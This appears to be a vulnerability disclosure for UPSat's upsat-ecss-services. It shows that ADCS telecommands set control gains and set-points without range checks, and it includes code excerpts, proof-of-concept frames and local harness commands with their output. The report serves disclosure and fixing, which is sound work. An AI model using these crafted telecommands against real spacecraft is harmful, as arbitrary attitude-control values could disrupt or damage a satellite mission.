### Overview

- Vendor : Libre Space Foundation, UPSat project
- Product : upsat-ecss-services
- Version : master, commit 616003e
- Vulnerability Class : Improper Input Validation (CWE-20)

### Description

A vulnerability was identified in the UPSat upsat-ecss-services function-management service. The `SET_VAL` branches for `ADCS_CTRL_GAIN` and `ADCS_SET_POINT` in `power_control_api()` decode three 16-bit values from the telecommand payload and store them directly into the global `control` structure. Neither the service layer nor the handler checks the values against any control-law limit. A single ST[8] telecommand with application ADCS, subtype PERFORM_FUNCTION, `data[0]=SET_VAL` and `data[1]=ADCS_CTRL_GAIN` or `ADCS_SET_POINT` therefore replaces the selected gains or set-points with arbitrary 16-bit values. The gain fields `k_bdot` and `k_pointing[0..1]` are unsigned and accept `0..65535`; the set-point fields `sp_roll`, `sp_pitch` and `sp_yaw` are signed and accept `-32768..32767`. Both command forms reach the handler and update the control structure without rejection.

### Vulnerability details

`platform/adcs/power_ctrl.c:94-105` — the two `SET_VAL` branches decode three 16-bit words straight into the global control structure:

```c
    else if (did == ADCS_CTRL_GAIN && fid == SET_VAL) {
        cnv8_16(&state[0], &control.k_bdot);
        cnv8_16(&state[2], &control.k_pointing[0]);
        cnv8_16(&state[4], &control.k_pointing[1]);
        SYSVIEW_PRINT("GAINS %d %d %d", control.k_bdot, control.k_pointing[0], control.k_pointing[1]);
    }
    else if(did == ADCS_SET_POINT && fid == SET_VAL) {
        cnv8_16(&state[0], &control.sp_roll);
        cnv8_16(&state[2], &control.sp_pitch);
        cnv8_16(&state[4], &control.sp_yaw);
        SYSVIEW_PRINT("SET POINTS %d %d %d", control.sp_roll, control.sp_pitch, control.sp_yaw);
    }
```

The control-structure declarations used by this build preserve the upstream field types: the three gain fields are `uint16_t`, while the three set-point fields are `int16_t`:

```c
typedef struct {
    uint16_t k_bdot;
    uint16_t k_pointing[2];
    int16_t sp_roll;
    int16_t sp_pitch;
    int16_t sp_yaw;
} control_data;
```

`services/function_management_service.c:30-33` — the service dispatches the `SET_VAL` payload without checking the parameter values:

```c
    } else if(fun_id == SET_VAL) {

        pkt->verification_state = SATR_OK;
        power_control_api((FM_dev_id)pkt->data[1], fun_id, &pkt->data[2]);

    }
```

The packet verification checks the frame structure, but no later check compares a gain or set-point with an allowed range.

### PoC

The attached `poc/poc_ctrl_gain.bin` and `poc/poc_set_point.bin` are ST[8]/PERFORM_FUNCTION frames containing six payload bytes of `0xFF`, for `ADCS_CTRL_GAIN` and `ADCS_SET_POINT` respectively. Place the attached driver in `harness_scan/`, build it, and send each frame to node 3:

```bash
./harness_scan/harness_scan_plain --node 3 < harness_scan/poc_ctrl_gain.bin
./harness_scan/harness_scan_plain --node 3 < harness_scan/poc_set_point.bin
```

### Observation

Both frames are accepted and routed to the ADCS handler:

```text
FRAME k=0 UNPACK rc=6 len=8 app=3 dest=6 type=8 sub=1
ROUTE node=3 ser_type=8 routed=1 rc=6
```

For the gain frame, all three unsigned fields become `65535`:

```text
SINK CONTROL k_bdot=65535 k_pointing=65535/65535 sp_roll=0 sp_pitch=0 sp_yaw=0
```

For the set-point frame, the initial gains remain unchanged and all three signed set-points become `-1`:

```text
SINK CONTROL k_bdot=10 k_pointing=1/20 sp_roll=-1 sp_pitch=-1 sp_yaw=-1
```

The two outputs confirm that arbitrary 16-bit values are stored in both groups of fields without a range check.

Earlier console captures of the same two command paths print the `0xFFFF` gain fields as `-1`; signed and unsigned renderings represent the same 16-bit values. The gain-frame capture is followed by the set-point capture.

![Gain values stored by the ADCS control command](image/adcs_control_gain_no_range_check/1796538580880.png)

![Set-point values stored by the ADCS control command](image/adcs_control_gain_no_range_check/1796538615220.png)

### References

- https://github.com/librespacefoundation/upsat-ecss-services (UPSat upsat-ecss-services upstream)
